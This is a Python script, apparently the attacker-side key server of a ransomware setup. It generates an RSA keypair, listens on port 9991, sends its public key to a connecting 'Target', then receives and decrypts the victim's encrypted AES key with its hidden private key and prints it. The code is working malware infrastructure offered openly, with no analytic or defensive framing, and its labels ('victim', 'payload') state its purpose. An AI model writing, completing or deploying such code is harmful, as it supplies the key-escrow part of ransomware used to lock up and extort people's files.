import socket
from cryptography.hazmat.primitives.asymmetric import rsa, padding
from cryptography.hazmat.primitives import hashes, serialization

def start_secure_server():
    print("[*] Generating Master 2048-bit RSA Keypair...")
    private_key = rsa.generate_private_key(public_exponent=65537, key_size=2048)
    public_key = private_key.public_key()

    pem_public = public_key.public_bytes(
        encoding=serialization.Encoding.PEM,
        format=serialization.PublicFormat.SubjectPublicKeyInfo
    )

    server = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    server.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    server.bind(("0.0.0.0", 9991))
    server.listen(1)
    print("[*] Secure Key Authority Online listening on port 9991...")

    conn, addr = server.accept()
    print(f"[!] Target connected from: {addr}")

    # 1. Send Public Key to Client
    conn.sendall(pem_public)
    conn.shutdown(socket.SHUT_WR) 

    # 2. Open a separate collection session to receive the encrypted key payload
    server.listen(1)
    conn2, addr2 = server.accept()
    encrypted_key = b""
    while True:
        chunk = conn2.recv(256)
        if not chunk:
            break
        encrypted_key += chunk

    # 3. Decrypt payload via our hidden Private Key
    try:
        decrypted_aes_key = private_key.decrypt(
            encrypted_key,
            padding.OAEP(
                mgf=padding.MGF1(algorithm=hashes.SHA256()),
                algorithm=hashes.SHA256(),
                label=None
            )
        )
        print(f"[🎉 SUCCESS] Decrypted victim's key securely: {decrypted_aes_key.decode('utf-8')}")
    except Exception as e:
        print(f"[-] Decryption failure: {e}")

    conn.close()
    conn2.close()

if __name__ == "__main__":
    start_secure_server()
